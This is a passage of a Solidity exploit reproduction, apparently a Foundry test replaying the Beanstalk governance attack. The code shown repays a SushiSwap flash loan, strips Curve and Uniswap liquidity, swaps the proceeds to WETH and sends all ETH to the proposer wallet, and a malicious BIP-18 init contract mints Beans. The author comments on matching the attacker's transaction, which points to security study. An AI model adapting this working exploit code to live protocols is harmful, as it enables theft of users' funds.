            // console.log("ETH balance: %s", address(this).balance);
            // console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            // console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            // console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            // console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            // console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            // console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));

            // BEAN3CRV_f.remove_liquidity_one_coin(bean3CRVreceived, 1, 0); // remove liquidity from BEAN:3CRV pool
            BEAN3CRV_f.remove_liquidity_one_coin(IERC20(address(BEAN3CRV_f)).balanceOf(address(this)), 1, 0); // remove liquidity from BEAN:3CRV pool
            // BEAN3CRV_f.remove_liquidity_one_coin(beanLUSDAmounts[1], 1, 1);
            // BEANLUSD_F.remove_liquidity_one_coin(beanLUSDAmounts[0], 0, 0);
            // BEANLUSD_F.remove_liquidity_one_coin(beanLUSDreceived, 1, 0);
            BEANLUSD_F.remove_liquidity_one_coin(IERC20(address(BEANLUSD_F)).balanceOf(address(this)), 1, 0); // remove liquidity from BEAN:LUSD pool


            console.log("BALABNCES AFTER LIQUIDITY REMOVAL");
            console.log("ETH balance: %s", address(this).balance);
            console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));

            

            // LUSD3CRV_fPool.exchange(
            //     0,
            //     1,
            //     // LUSD.balanceOf(address(this)),
            //     15_000_000*1e18, // min amount of 3CRV to receive (slippage control)
            //     0
            // );


            console.log("LUSD before repayment", LUSD.balanceOf(address(this)));
            console.log("LUSD to repay: ", amountOwed);
            console.log(amountOwed < LUSD.balanceOf(address(this)));
            LUSD.safeTransfer(address(SushiSwap), amountOwed); // send LUSD back to SushiSwap

            console.log("END OF V2CALL - SUSHI");
    }

    function handleProfit() internal{
        console.log("PROFIT BALANCES:"); //also checking if I forgot to exhange any bean-type tokens into tokens like USDC/DAI/USDT
        console.log("DAI balance: %s", DAI.balanceOf(address(this)));
        console.log("USDC balance: %s", USDC.balanceOf(address(this)));
        console.log("USDT balance: %s", USDT.balanceOf(address(this)));
        console.log("THREECRV balance: %s", THREECRV.balanceOf(address(this)));
        console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
        console.log("BEAN balance: %s", BEAN.balanceOf(address(this))); // tiny amount left over - less than a millionth of a bean
        console.log("BEAN3CRV_f balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
        console.log("BEANLUSD_F balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
        console.log("UniswapBEAN3 balance: %s", UniswapBEAN3.balanceOf(address(this)));

        // console.log("LP totalSupply: %s", UniswapBEAN3.totalSupply());
        // console.log("Your LP share: %s", UniswapBEAN3.balanceOf(address(this)));

        IERC20(address(UniswapBEAN3)).forceApprove(address(UniswapBEAN3), type(uint256).max);
        IERC20(address(UniswapBEAN3)).transfer(address(UniswapBEAN3), IERC20(address(UniswapBEAN3)).balanceOf(address(this))); //send UniswapBEAN3 back to the contract
        
    //    (uint256 amount0, uint256 amount1) = UniswapBEAN3.burn(address(this));
        UniswapBEAN3.burn(address(this)); //burn the UniswapBEAN3 contract to get the BEAN back
    //    console.log("token0: %s", UniswapBEAN3.token0()); // ok this is WETH
    //    console.log("token1: %s", UniswapBEAN3.token1()); //this is BEAN
    //    console.log("UniswapBEAN3 amounts: %s, %s", amount0 / 1e18, amount1 / 1e6); //woah why is this so incorrect compared to the actual transaction
      
       //it should be 10k WETH and 32M Bean
       // im getting a crazy large amount (althohgh I technically got less LP token ~0.49 compared to the attackers 0.54).... I think it may have more do just with the reserves at this block? not really sure tbh it must be though
        // 1,009,952 WETH
       // 33,095,213 ETH (this is correct cuz I dealt it the correct liquidity in my .t.sol, butidk about WETH)
       // ok I just also had to also deal WETH in my .t.sol to ~10k as well
       // also I think in this test environment the total amount of LP tokens is off and I should probably set that if i want to be exact but whatever

    //    IUniswapV2Pair UNISWAP_DAI_USD = IUniswapV2Pair(0x5777d92f208679DB4b9778590Fa3CAB3aC9e2168);

        // ISwapRouter UNISWAP_DAI_USD = ISwapRouter(0x5777d92f208679DB4b9778590Fa3CAB3aC9e2168);// oh wait this is the pool address not the actual rouuter

        ISwapRouter UNISWAP_ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    
        //swap all DAI to USDC using Uniswap V3 pool

    //    UNISWAP_DAI_USD.forceApprove(address(UNISWAP_DAI_USD), type(uint256).max);
        DAI.forceApprove(address(UNISWAP_ROUTER), type(uint256).max);
        USDC.forceApprove(address(UNISWAP_ROUTER), type(uint256).max);
        USDT.forceApprove(address(UNISWAP_ROUTER), type(uint256).max);

        // UNISWAP_DAI_USD.swap(
        //     address(this), // sender
        //     address(this), // recipient

        // )



        //ok this is technically corrrect as the attacker did it but since I withdrew all my profit as USDC i dont need a few of these
        // UNISWAP_ROUTER.exactInputSingle(
        //     ISwapRouter.ExactInputSingleParams({
        //         tokenIn: address(DAI),
        //         tokenOut: address(USDC),
        //         fee: 100, // 0.05% fee
        //         recipient: address(this),
        //         deadline: block.timestamp + 50,
        //         amountIn: DAI.balanceOf(address(this)),
        //         amountOutMinimum: 0, // no slippage control
        //         sqrtPriceLimitX96: 0
        //     })
        // );
        // console.log("DAI to USDC swap done");

        UNISWAP_ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 3000, // 0.05% fee
                recipient: address(this),
                deadline: block.timestamp + 50,
                amountIn: USDC.balanceOf(address(this)),
                amountOutMinimum: 0, // no slippage control
                sqrtPriceLimitX96: 0
            })
        );
        // console.log("USDC to WETH swap done");

        // UNISWAP_ROUTER.exactInputSingle(
        //     ISwapRouter.ExactInputSingleParams({
        //         tokenIn: address(USDT),
        //         tokenOut: address(WETH),
        //         fee: 3000, // Use 100 for 0.01% pool, or 500/3000 if that's the pool with liquidity
        //         recipient: address(this),
        //         deadline: block.timestamp + 50,
        //         amountIn: USDT.balanceOf(address(this)), // or the specific amount you want to swap
        //         amountOutMinimum: 0, // no slippage control (set >0 for safety)
        //         sqrtPriceLimitX96: 0
        //     })
        // );
        // console.log("USDT to WETH swap done");
    console.log("FINAL BALANCES:"); //also checking if I forgot to exhange any bean-type tokens into tokens like USDC/DAI/USDT
        console.log("DAI balance: %s", DAI.balanceOf(address(this)));
        console.log("USDC balance: %s", USDC.balanceOf(address(this)));
        console.log("USDT balance: %s", USDT.balanceOf(address(this)));
        console.log("THREECRV balance: %s", THREECRV.balanceOf(address(this)));
        console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
        console.log("BEAN balance: %s", BEAN.balanceOf(address(this))); // tiny amount left over - less than a millionth of a bean
        console.log("BEAN3CRV_f balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
        console.log("BEANLUSD_F balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
        console.log("UniswapBEAN3 balance: %s", UniswapBEAN3.balanceOf(address(this)));
        console.log("WETH balance: %s", WETH.balanceOf(address(this))); // this is the final amount of WETH I have after all the swaps

        //then transfer 250k to ukraine wallet but no point doing it here its a simple transfer

        // WETH.transfer(proposer, WETH.balanceOf(address(this))); // transfer 10k WETH to proposer wallet well I guess he unrwaps it
        WETH.withdraw(WETH.balanceOf(address(this))); // unwrap WETH to ETH
        (bool success, ) = proposer.call{value: address(this).balance}(""); // transfer all ETH to proposer wallet
        require(success, "Transfer to proposer failed");

    }


    function approveEverything() internal {
        
    }

    receive() external payable {
        // console.log("Received %s wei", msg.value);
    }

}


abstract contract IBean {
    function mint(address account, uint256 amount) public virtual returns (bool);
}

contract InitBip18 {
    address private constant bean = 0xDC59ac4FeFa32293A95889Dc396682858d52e5Db; // Bean Address
    address private proposerWallet;// Proposer Wallet
    address private ukraineWallet;
    uint256 private constant proposerAmount = 10_000 * 1e6; // 10,000 Beans
    uint256 private constant donationAmount = 250_000 * 1e6; // 250,000 Beans

    //so I can set addresses in testing environment
    constructor(address _proposerWallet, address _ukraineWallet) { 
        proposerWallet = _proposerWallet;
        ukraineWallet = _ukraineWallet;
    }


    function init() external {
        IBean(bean).mint(proposerWallet, proposerAmount);
        IBean(bean).mint(ukraineWallet, donationAmount);
    }
}
